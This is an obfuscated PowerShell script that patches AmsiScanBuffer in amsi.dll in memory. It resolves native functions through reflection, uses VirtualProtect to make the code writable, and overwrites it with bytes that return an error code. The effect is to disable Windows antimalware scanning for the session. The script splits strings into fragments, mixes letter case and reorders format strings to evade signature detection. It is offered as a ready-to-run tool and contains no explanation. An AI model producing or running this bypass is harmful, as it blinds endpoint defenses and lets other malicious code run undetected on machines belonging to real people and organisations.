$template_var_name_01 = [aPpDoMain]::CuRrENTdOMaIn;
$template_var_name_26 = [systEM.RUnTimE.iNterOPserViCEs.mArShal];
$template_var_name_02 = $template_var_name_01.gEtasseMBlIes();
$template_var_name_04 = ($template_var_name_02 | ? {$_.gLoBalaSsEmbLyCacHe -And $_.locaTIoN.sPliT('\\')[-1].eqUaLS("Sy`st`em.`dl`l") }).GetTyPE(("{4}{0}{2}{6}{5}{1}{8}{7}{3}" -F 'soft.','Nat','Win3' ,'hods','Micro','afe','2.Uns', 'Met','ive') );
function template_var_name_31 {
    Param ($template_var_name_05, $template_var_name_06)
    $template_var_name_33 = "Ge"+"t"+"Mo"+"du"+"leH"+"an"+"dle";
    $template_var_name_32 = "Ge"+"tP"+"roc"+"Ad"+"d"+"res"+"s";
    $template_var_name_07 = $template_var_name_04.gEtMeTHOD($template_var_name_33);
    $template_var_name_07= $template_var_name_07.INvOKe($null, @($template_var_name_05));
    $template_var_name_08=@();
    $template_var_name_04.GetMethods() | fOreAch-ObjECt {If($_.Name -eq $template_var_name_32) {$template_var_name_08+=$_}};
    $template_var_name_09 = $template_var_name_08[0];
    $template_var_name_10 = $template_var_name_09.InVoke($null, @($template_var_name_07,$template_var_name_06 ));
    return $template_var_name_10;
}
function template_var_name_32 {
    Param (
        [Parameter(Position=0, Mandatory=$True)][Type[]] $template_var_name_11,
        [Parameter(Position=1)][Type] $template_var_name_12 = [Void]
    )
    $template_var_name_13 = $template_var_name_01.defiNeDyNAmICASsEmBly((new-obJECT sYStEm.RefLEcTioN.aSsEMbLYNAME("Ref"+"le"+"cte"+"dDel"+"egate")), [sYSteM.refLeCtiOn.emIt.ASSeMblyBuILDERaCCEss]::rUn);
    $template_var_name_14 = $template_var_name_13.deFiNEdYnaMICmODULe("In"+"Memo"+"ryMo"+"dule", $false);
    $template_var_name_15 = $template_var_name_14.definetYPe("MyDelegateType", "Cla"+"ss, Pub"+"lic, Seal"+"ed, AnsiC"+"lass, Aut"+"oCla"+"ss", [sYsTem.MULTIcAsTdeLEgate]);
    $template_var_name_15.DEFineconstrucTor("RTS"+"pecial"+"Nam"+"e, Hid"+"eBy"+"Sig, Pu"+"bli"+"c", [SYSTEM.reFLECtIoN.CALlIngcoNventIoNS]::staNDARd, $template_var_name_11).sEtImpleMentAtioNFlaGS("Run"+"time,"+" Man"+"age"+"d");
    $template_var_name_19 = $template_var_name_15.dEFiNeMethoD("I"+"nvok"+"e", "Pu"+"blic, Hi"+"deBy"+"Sig, New"+"Slot, Virtual", $template_var_name_12, $template_var_name_11);
    $template_var_name_19.SetimPLEmentaTIOnfLAgs("Run"+"time, Man"+"aged");
    return $template_var_name_15.CreateTyPE();
}
$template_var_name_18 = "Am"+"s"+"i"+"Sca"+"nB"+"uf"+"fe"+"r";
$template_var_name_25 = "ke"+"rnel"+"32."+"dl"+"l";
$template_var_name_30 = "am"+"si."+"d"+"l"+"l";
$template_var_name_20 = template_var_name_31 $template_var_name_30 $template_var_name_18;
$template_var_name_21 = [byte[]] (0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3);
$template_var_name_27 = "Op"+"en"+"P"+"r"+"oce"+"ss";
$template_var_name_28 = "V"+"ir"+"tu"+"alP"+"rot"+"e"+"ct";
$template_var_name_29 = "W"+"ri"+"teP"+"roc"+"ess"+"M"+"e"+"mo"+"ry";
$template_var_name_23 = 0;
$template_var_name_24 =0;
$template_var_name_26::getdelEGaTEfOrfuNcTiOnPOINTEr((template_var_name_31 $template_var_name_25 $template_var_name_28), (template_var_name_32 @([IntPtr], [UIntPtr], [UInt32], [UInt32].mAkeByReFTYPE()) ([Bool]))).iNVokE($template_var_name_20, [uint32]$template_var_name_21.LengTh, 4, [ref]$template_var_name_23) | Out-Null;
$template_var_name_26::COpY($template_var_name_21, 0, $template_var_name_20, $template_var_name_21.LEngtH);
$template_var_name_26::gETDeLEGaTeforfUnCtIoNpoINter((template_var_name_31 $template_var_name_25 $template_var_name_28), (template_var_name_32 @([IntPtr], [UIntPtr], [UInt32], [UInt32].maKEBYrEFType()) ([Bool]))).InvOKE($template_var_name_20, [uint32]$template_var_name_21.LeNgTh, $template_var_name_23, [ref]$template_var_name_24) | Out-Null;
Write-Output "Done!";
